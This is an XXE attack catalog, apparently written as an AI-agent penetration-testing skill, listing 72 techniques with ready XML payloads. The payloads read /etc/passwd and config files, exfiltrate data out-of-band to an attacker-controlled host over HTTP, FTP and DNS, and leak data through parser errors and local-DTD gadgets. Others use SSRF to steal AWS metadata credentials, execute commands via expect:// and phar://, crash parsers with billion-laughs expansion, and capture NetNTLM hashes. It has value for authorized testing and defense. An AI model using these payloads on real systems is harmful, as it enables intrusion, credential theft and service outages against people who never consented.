# XXE Technique Catalog (70+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete XML
payload and when to use it. Grouped A–I. Foundation is PortSwigger; advanced entries
draw on HackTricks, PayloadsAllTheThings, the GoSecure local-DTD research, and
bug-bounty/CVE writeups (cited in the topic files). Replace file paths with
`/etc/hostname` or a scoped canary, and point every callback at `‹YOUR-HOST›` you own.

> Count check: §A 8 · §B 12 · §C 8 · §D 6 · §E 9 · §F 12 · §G 6 · §H 5 · §I 6 = **72**
> distinct techniques. Pick by output channel (`01`) and parser (`06`).

---

## §A — Classic in-band file read

Entity value surfaces in the HTTP response. Reference `&xxe;` in a reflected node.

**▸ A1. Basic external general entity.** The canonical read.
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```

**▸ A2. `PUBLIC` instead of `SYSTEM`.** Equivalent; dodges filters keyed on `SYSTEM`.
```xml
<!DOCTYPE r [ <!ENTITY xxe PUBLIC "any" "file:///etc/passwd"> ]>
```

**▸ A3. Windows path read.** When the target is Windows.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///c:/boot.ini"> ]>
```

**▸ A4. UNC / SMB path (Windows).** Forces SMB auth → NetNTLM hash capture / SSRF.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "\\‹YOUR-HOST›\share\x"> ]>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file://‹YOUR-HOST›/share/x"> ]>
```

**▸ A5. Directory listing.** libxml2/PHP return a listing for a `file://` dir.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/"> ]>
```

**▸ A6. `<!ELEMENT … ANY>` to free the content model.** When a schema/DTD otherwise
rejects raw entity text in the node.
```xml
<!DOCTYPE r [ <!ELEMENT r ANY><!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```

**▸ A7. Multiple entities / probe several nodes at once.** Reflections are per-field;
spray to find the one that echoes.
```xml
<!DOCTYPE r [ <!ENTITY a SYSTEM "file:///etc/hostname">
             <!ENTITY b SYSTEM "file:///etc/passwd"> ]>
<r><n>&a;</n><m>&b;</m></r>
```

**▸ A8. `expect`/entity in an attribute-ish reflected field.** Put `&xxe;` wherever the
app round-trips a value (name, comment, filename) that renders back to you — stored
in-band read.

---

## §B — Protocol & wrapper vectors

Swap the `file://` scheme for a wrapper the parser supports. Which ones are live
depends entirely on the engine (`06`).

**▸ B1. `php://filter` base64 (PHP/libxml).** Reads source/binary safely as base64 —
defeats "file has `<`/`&`/newlines" truncation. ★
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM
  "php://filter/convert.base64-encode/resource=/var/www/html/config.php"> ]>
<r>&xxe;</r>
```

**▸ B2. `php://filter` read chain.** Explicit read filter form; same effect.
```
php://filter/read=convert.base64-encode/resource=index.php
```

**▸ B3. `data://` wrapper (PHP).** Inline a payload/DTD as a data URI; stage a nested
read.
```xml
<!DOCTYPE r [ <!ENTITY % init SYSTEM
  "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk"> %init; ]>
```

**▸ B4. `expect://` RCE (PHP, expect ext loaded).** Command execution. Lab/permitted
only. ★
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "expect://id"> ]>
<r>&xxe;</r>
```

**▸ B5. `phar://` → deserialization (PHP).** Point at an uploaded `.phar`; parsing its
manifest triggers PHP object injection → RCE via a gadget chain.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "phar:///var/www/uploads/evil.phar/x"> ]>
```

**▸ B6. `jar:` staging (Java).** Downloads a remote archive to a temp file and *keeps
it open during parse* — a file-write/upload-staging primitive for RCE chains. ★
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "jar:http://‹YOUR-HOST›/evil.zip!/file.txt"> ]>
```

**▸ B7. `netdoc:` (Java).** Legacy alias for `file:`; reads files/dirs and sometimes
bypasses `file:`-scheme filters.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "netdoc:/etc/passwd"> ]>
```

**▸ B8. `http(s)://` (SSRF).** Any parser that fetches URLs → server-side request.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
```

**▸ B9. `ftp://` (exfil & SSRF).** Primary channel for multi-line/binary OOB exfil
(newlines survive FTP where they break HTTP URLs); also reaches internal FTP.
```xml
<!ENTITY % exfil SYSTEM "ftp://‹YOUR-HOST›:2121/%file;">
```

**▸ B10. `gopher://` (Java <PATCH / curl-backed).** Arbitrary TCP bytes → attack
Redis/SMTP/internal protocols. Scheme support is parser/version-specific.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_FLUSHALL"> ]>
```

**▸ B11. `dict://`.** Probe/interact with text protocols; banner-grab internal ports.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "dict://127.0.0.1:11211/stats"> ]>
```

**▸ B12. `compress.zlib://` / `zip://` (PHP).** Read a member of an uploaded archive,
or wrap a `php://filter` chain to decompress on read.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "zip:///var/www/uploads/x.zip#secret.txt"> ]>
```

---

## §C — Blind out-of-band (OOB) exfiltration

No reflection. Host an external DTD; use parameter entities to build an exfil request.
Full mechanics in `04`.

**▸ C1. OOB detection ping (general entity).** Confirm the parser reaches out.
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://‹YOUR-HOST›/ping"> ]>
<foo>&xxe;</foo>
```

**▸ C2. OOB detection ping (parameter entity).** When general entities are silent.
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-HOST›/ping"> %xxe; ]>
```

**▸ C3. External-DTD HTTP exfil (the standard pattern).** ★
Payload sent to target:
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-HOST›/x.dtd"> %xxe; ]>
```
Hosted `x.dtd`:
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
%eval; %exfil;
```

**▸ C4. FTP exfil for newline/binary data.** Swap the exfil scheme to FTP so multi-line
`/etc/passwd` survives. ★
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://‹YOUR-HOST›:2121/%file;'>">
%eval; %exfil;
```

**▸ C5. php://filter base64 OOB.** Base64 the file first so it's URL-safe, then HTTP
exfil (best general-purpose blind read on PHP).
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
%eval; %exfil;
```

**▸ C6. DNS-only exfil (no inbound HTTP/FTP).** When egress is DNS-only; leak short
values as subdomain labels.
```xml
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://%file;.‹YOUR-HOST›/'>">
```

**▸ C7. Two-stage DTD.** Target fetches a tiny stage-1 DTD that pulls a full stage-2;
useful when the injection point length-limits the inline DTD.
```xml
<!-- stage1.dtd --> <!ENTITY % s2 SYSTEM "http://‹YOUR-HOST›/stage2.dtd"> %s2;
```

**▸ C8. Nested general-entity exfil (no external DTD).** Some parsers allow building a
general entity in the internal subset that carries data — rarer, but no hosting of a
separate DTD needed.
```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % eval "<!ENTITY exfil SYSTEM 'http://‹YOUR-HOST›/?d=%file;'>">
  %eval; ]>
<foo>&exfil;</foo>
```

---

## §D — Error-based exfiltration

No reflection, no outbound network — but parser errors are returned. Smuggle data into
a bogus path. Mechanics in `04`/`05`.

**▸ D1. Error-based via hosted DTD (nonexistent path).** ★
Hosted DTD:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval; %error;
```
→ error leaks the file in the path.

**▸ D2. Error-based, data in URL scheme.** Variant that puts the file in the host part
of a bad URL — sometimes surfaces where a bad `file://` path does not.
```xml
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'https://%file;.invalid/'>">
```

**▸ D3. Local-DTD gadget (Linux fontconfig) — zero OOB.** Reuse a DTD already on disk;
redefine one of its parameter entities to run the error-based chain. ★
```xml
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
  <!ENTITY % constant 'aaa)>
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval; &#x25;error;
    <!ELEMENT aa (bb'>
  %local_dtd; ]>
```

**▸ D4. Local-DTD gadget (GNOME docbookx).** Alternate path when fontconfig is absent.
```xml
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamsa 'aaa)>
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///x/&#x25;file;&#x27;>">
    &#x25;eval; &#x25;error;
    <!ENTITY test "aa'>
  %local_dtd; ]>
```

**▸ D5. Local-DTD gadget (Windows WBEM).** `.NET`/MSXML targets.
```xml
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///C:/Windows/System32/wbem/xml/cim20.dtd">
  <!ENTITY % SuperClass '>
    <!ENTITY &#x25; file SYSTEM "file:///C:/Windows/win.ini">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///x/&#x25;file;&#x27;>">
    &#x25;eval; &#x25;error; <!ENTITY test "'>
  %local_dtd; ]>
```

**▸ D6. DTD-probe for a local gadget.** Confirm a candidate DTD exists via its error.
```xml
<!DOCTYPE r [ <!ENTITY % d SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd"> %d; ]>
```
(No error ⇒ file exists and parsed ⇒ gadget candidate. See `05` for the file list.)

---

## §E — Restricted / no-DOCTYPE / encoding

When `DOCTYPE` or external entities are blocked, or a WAF matches your bytes.

**▸ E1. XInclude text read.** No `DOCTYPE` needed; you only control one value. ★
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/></foo>
```

**▸ E2. XInclude via php://filter.** Base64 a non-text file through XInclude.
```xml
<xi:include parse="text"
  href="php://filter/convert.base64-encode/resource=/etc/passwd"/>
```

**▸ E3. XInclude SSRF.** Pull a remote/internal URL through XInclude.
```xml
<xi:include parse="xml" href="http://169.254.169.254/latest/meta-data/"/>
```

**▸ E4. UTF-16 (BOM) encoding bypass.** Re-encode the whole payload so UTF-8 signature
filters miss it. ★
```
iconv -f UTF-8 -t UTF-16BE payload.xml > payload-utf16.xml   # send as-is
```

**▸ E5. UTF-7 encoding bypass.** Declare `encoding="UTF-7"` and encode the markup;
legacy parsers decode it into live tags.
```xml
<?xml version="1.0" encoding="UTF-7"?>
+ADw-!DOCTYPE r +AFs- … +AF0-+AD4-
```

**▸ E6. Non-standard charset (ISO-8859 / cp037 EBCDIC).** Some stacks accept exotic
encodings; re-encode to slip signatures.

**▸ E7. CDATA-wrapped exfil.** Wrap file contents in `<![CDATA[ … ]]>` so `<`/`&` in
the data don't break well-formedness when reflected.
```xml
<!ENTITY % wrapper "<!ENTITY exfil '<![CDATA[%file;]]>'>">
```

**▸ E8. SYSTEM-id obfuscation.** Whitespace/newlines/comments inside the declaration,
or mixed case on the scheme, to defeat crude string filters.
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM
   "FILE:///etc/passwd"> ]>
```

**▸ E9. Parameter-entity-only environment.** General entities stripped but DTD on:
do everything with `%` entities (ping, exfil, error-based) — see §C/§D. This is the
default mode for most modern blind XXE.

---

## §F — Injection-surface-specific vectors

Same entities, format-specific wrapping (`02` has discovery detail).

**▸ F1. SVG classic read.** Stored XXE via image upload. ★
```xml
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text x="0" y="20">&xxe;</text></svg>
```

**▸ F2. SVG OOB (parameter entity).** When SVG entities don't render but still resolve.
```xml
<svg xmlns="http://www.w3.org/2000/svg">
<!DOCTYPE svg [<!ENTITY % d SYSTEM "http://‹YOUR-HOST›/x.dtd">%d;]></svg>
```

**▸ F3. DOCX / XLSX / PPTX.** Inject into the inner XML part, repack with `zip`.
```xml
<!-- word/document.xml, line 2 -->
<!DOCTYPE r [<!ENTITY % d SYSTEM "http://‹YOUR-HOST›/x.dtd">%d;]>
```

**▸ F4. ODF (content.xml).** Same ZIP+XML approach for ODT/ODS/ODP.

**▸ F5. SAML response.** Inject into the (base64'd) `SAMLResponse` XML; fires pre-auth
where entities resolve before signature check (`07`).
```xml
<samlp:Response …><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
  <saml:Issuer>&xxe;</saml:Issuer>…
```

**▸ F6. SOAP envelope.** `DOCTYPE` in the envelope; CDATA-wrap if the stack rejects it.
```xml
<soap:Envelope><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
  <soap:Body>&xxe;</soap:Body></soap:Envelope>
```

**▸ F7. XML-RPC.** `DOCTYPE` ahead of `<methodCall>`.
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<methodCall><methodName>x</methodName>
  <params><param><value><string>&xxe;</string></value></param></params></methodCall>
```

**▸ F8. RSS/Atom feed import.** `DOCTYPE` in the feed; blind → OOB.
```xml
<!DOCTYPE rss [<!ENTITY % d SYSTEM "http://‹YOUR-HOST›/x.dtd">%d;]><rss>…</rss>
```

**▸ F9. GPX / KML.** Upload a track/placemark file with a `DOCTYPE`.

**▸ F10. plist.** Device-management / app backends; native `<!DOCTYPE plist …>` makes
injection look legitimate.
```xml
<!DOCTYPE plist [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<plist><dict><key>x</key><string>&xxe;</string></dict></plist>
```

**▸ F11. JSON→XML Content-Type switch.** Flip `application/json` →
`application/xml`, send an XML body with a `DOCTYPE`. ★
```http
Content-Type: application/xml

<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r><q>&xxe;</q></r>
```

**▸ F12. Second-order / stored XXE.** Submit XML that is parsed later by an async
import/worker; pair with OOB so the delayed fire still reports back.

---

## §G — SSRF & internal reach via XXE

External entity → server-side request. Pivot targets.

**▸ G1. AWS IMDSv1 credentials.** ★
```xml
<!ENTITY % x SYSTEM
 "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```
then read `…/security-credentials/‹role›` for the key/secret/token.

**▸ G2. GCP metadata.** Needs the `Metadata-Flavor: Google` header, which XXE can't set
— usually limited to confirming reachability of `metadata.google.internal`.
```xml
<!ENTITY % x SYSTEM
 "http://metadata.google.internal/computeMetadata/v1/">
```

**▸ G3. Azure / Alibaba metadata.** Azure IMDS needs a header too; Alibaba is header-
less.
```xml
<!ENTITY % x SYSTEM "http://100.100.100.200/latest/meta-data/">
```

**▸ G4. Internal service file/endpoint read.** Reach an internal-only URL and (if
in-band) read its body.
```xml
<!ENTITY xxe SYSTEM "http://internal.local/admin/secret.txt">
```

**▸ G5. Internal port scan (timing/error oracle).** Point entities at
`http://127.0.0.1:‹PORT›/`; distinguish open/closed by response time or error text.

**▸ G6. gopher → internal protocol.** Craft raw bytes to Redis/Memcached/SMTP when the
parser's `gopher://` is live (`B10`).

---

## §H — Denial of service (lab / permitted scope only)

**▸ H1. Billion laughs (exponential general entities).**
```xml
<!DOCTYPE l [<!ENTITY a "aa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]>
<l>&d;</l>
```

**▸ H2. Parameter-entity blowup.** Pipping's variant; defeats general-entity-only
limits by expanding with `%` entities in the DTD.

**▸ H3. Quadratic blowup.** One large entity referenced tens of thousands of times —
linear memory, quadratic time; slips exponential-expansion guards.
```xml
<!DOCTYPE l [<!ENTITY a "AAAA…(50kB)…">]><l>&a;&a;&a;…(×50000)…</l>
```

**▸ H4. External-resource hang.** Entity points at a blocking/huge source.
```xml
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///dev/random">]><r>&xxe;</r>
```

**▸ H5. Decompression / jar-zip bomb.** `jar:`/`zip:`/`compress.zlib://` at a crafted
archive to exhaust memory on decompress.

---

## §I — RCE & advanced chains

**▸ I1. PHP `expect://` RCE.** Direct command exec where the extension is loaded
(`B4`). ★
```xml
<!DOCTYPE r [<!ENTITY xxe SYSTEM "expect://id">]><r>&xxe;</r>
```

**▸ I2. PHP `phar://` deserialization → RCE.** XXE triggers phar metadata unserialize
→ POP chain (`B5`). Pair with an upload that lands a `.phar`.

**▸ I3. Java `jar:` staging + upload gadget.** `jar:` holds a fetched archive in a
predictable temp path during parse; combine with a second bug (path traversal / known
tmp dir) to drop a file for RCE (`B6`).

**▸ I4. XSLT external/extension → RCE.** If the XML feeds an XSLT engine, abuse
`document()`/`xsl:include` for SSRF/read and extension functions (Xalan/Saxon-PE) for
code exec.
```xml
<xsl:value-of select="document('http://‹YOUR-HOST›/x')"/>
```

**▸ I5. SAML XXE → auth bypass.** XXE that fires before signature validation lets you
read the SP's key material / forge context → authentication bypass (`07`).

**▸ I6. UNC → NetNTLM relay (Windows).** `A4`'s SMB fetch captures/relays the service
account's NetNTLM hash → lateral movement (chain with `ntlmrelayx`).

---

## Choosing fast

- Value echoes? → §A (+ §B wrappers for binary/source).
- Nothing echoes, egress allowed? → §C (OOB); FTP/`php://filter` for messy data.
- No egress but errors leak? → §D (hosted, then local-DTD gadget for zero-OOB).
- `DOCTYPE`/externals blocked, or WAF? → §E (XInclude, encoding) + `06`.
- It's a file/SAML/SOAP/feed? → §F.
- `file://` dead but URLs work? → §G (SSRF + metadata).
- Need RCE/DoS and it's in scope? → §I / §H.
